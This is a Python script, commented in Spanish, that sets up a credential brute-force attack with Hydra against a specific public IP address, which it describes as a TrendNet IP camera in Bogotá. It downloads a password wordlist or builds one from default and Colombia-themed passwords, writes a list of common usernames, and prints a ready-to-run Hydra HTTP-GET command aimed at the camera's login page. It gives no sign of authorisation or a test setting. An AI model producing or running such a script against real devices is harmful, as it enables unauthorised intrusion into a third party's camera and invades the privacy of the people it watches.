"""
🔥 HYDRA BRUTE FORCE - TrendNet Camera Attack
Descarga rockyou.txt y ejecuta ataque profesional
Target: 186.85.10.195:80 (TrendNet TV-IP400, Bogotá)
"""
import sys, io, os, subprocess, urllib.request
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

def log(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")

log("="*70)
log("🔥 HYDRA BRUTE FORCE ATTACK")
log("="*70)
log("Target: 186.85.10.195:80 (TrendNet TV-IP400)")
log("="*70 + "\n")

# Target info
target_ip = "186.85.10.195"
target_port = "80"
target_path = "/Content.htm"

# Crear directorio para wordlists
wordlist_dir = "wordlists"
os.makedirs(wordlist_dir, exist_ok=True)

# PASO 1: Descargar rockyou.txt (versión pequeña para test)
log("[1] DESCARGANDO DICCIONARIO ROCKYOU.TXT")
log("-"*70)

# URL de rockyou.txt (versión comprimida)
rockyou_url = "https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt"
rockyou_small_url = "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10-million-password-list-top-1000.txt"

wordlist_file = os.path.join(wordlist_dir, "passwords.txt")

log(f"  Descargando diccionario...")
log(f"  URL: {rockyou_small_url}")

try:
    urllib.request.urlretrieve(rockyou_small_url, wordlist_file)
    log(f"  ✅ Descargado: {wordlist_file}")
    
    # Contar líneas
    with open(wordlist_file, 'r', encoding='latin-1', errors='ignore') as f:
        password_count = sum(1 for _ in f)
    
    log(f"  📊 Contraseñas en diccionario: {password_count}")
    
except Exception as e:
    log(f"  ⚠️  Error descargando: {e}")
    log(f"  Creando diccionario custom...")
    
    # Si falla, crear diccionario custom
    custom_passwords = [
        'admin', 'password', '12345', '123456', '1234', 'admin123',
        'password123', 'root', '123456789', 'qwerty', 'abc123',
        'letmein', 'monkey', '1234567890', 'dragon', 'master',
        'colombia', 'Colombia', 'bogota', 'Bogota', 'camera',
        'trendnet', 'TrendNet', 'default', 'pass', '111111',
        '000000', 'admin1', 'welcome', 'login', 'changeme',
        '888888', '666666', '123123', 'password1', 'admin@123'
    ]
    
    with open(wordlist_file, 'w') as f:
        for pwd in custom_passwords:
            f.write(pwd + '\n')
    
    password_count = len(custom_passwords)
    log(f"  ✅ Diccionario custom creado: {password_count} passwords")

# PASO 2: Crear lista de usuarios
log("\n[2] CREANDO LISTA DE USUARIOS")
log("-"*70)

users_file = os.path.join(wordlist_dir, "users.txt")
common_users = [
    'admin',
    'root',
    'Administrator',
    'user',
    'camera',
    'guest',
    'default',
    'support',
    'supervisor'
]

with open(users_file, 'w') as f:
    for user in common_users:
        f.write(user + '\n')

log(f"  ✅ Usuarios: {len(common_users)}")

# PASO 3: Preparar comando Hydra
log("\n[3] PREPARANDO COMANDO HYDRA")
log("-"*70)

# Comando Hydra para HTTP Basic Auth
hydra_cmd = [
    'hydra',
    '-L', users_file,           # Lista de usuarios
    '-P', wordlist_file,         # Lista de passwords
    '-t', '4',                   # 4 threads (no muy agresivo)
    '-w', '10',                  # Timeout 10 segundos
    '-f',                        # Stop on first success
    '-V',                        # Verbose
    f'{target_ip}',
    f'http-get',
    f'{target_path}'
]

log(f"  Comando preparado:")
log(f"  {' '.join(hydra_cmd)}")

log(f"\n  📊 ESTADÍSTICAS DEL ATAQUE:")
log(f"    Target: {target_ip}:{target_port}{target_path}")
log(f"    Usuarios: {len(common_users)}")
log(f"    Passwords: {password_count}")
log(f"    Combinaciones totales: {len(common_users) * password_count}")
log(f"    Threads: 4")
log(f"    Estimado: ~{(len(common_users) * password_count) / 4} segundos")

log("\n🔥 LISTO PARA EJECUTAR HYDRA")
log("="*70)
log("\nComando manual si Hydra no instalado:")
log(f"  hydra -L {users_file} -P {wordlist_file} -t 4 -f -V {target_ip} http-get {target_path}")

log("\n💡 ALTERNATIVA - Curl brute force:")
log(f"  Ver: passwords.txt y probar manualmente")

# Mostrar primeras 10 passwords
log("\n📋 PRIMERAS 10 PASSWORDS DEL DICCIONARIO:")
with open(wordlist_file, 'r', encoding='latin-1', errors='ignore') as f:
    for i, line in enumerate(f):
        if i >= 10:
            break
        log(f"  {i+1}. {line.strip()}")

log("\n✅ PREPARACIÓN COMPLETADA")
log(f"📁 Archivos creados:")
log(f"  - {wordlist_file}")
log(f"  - {users_file}")
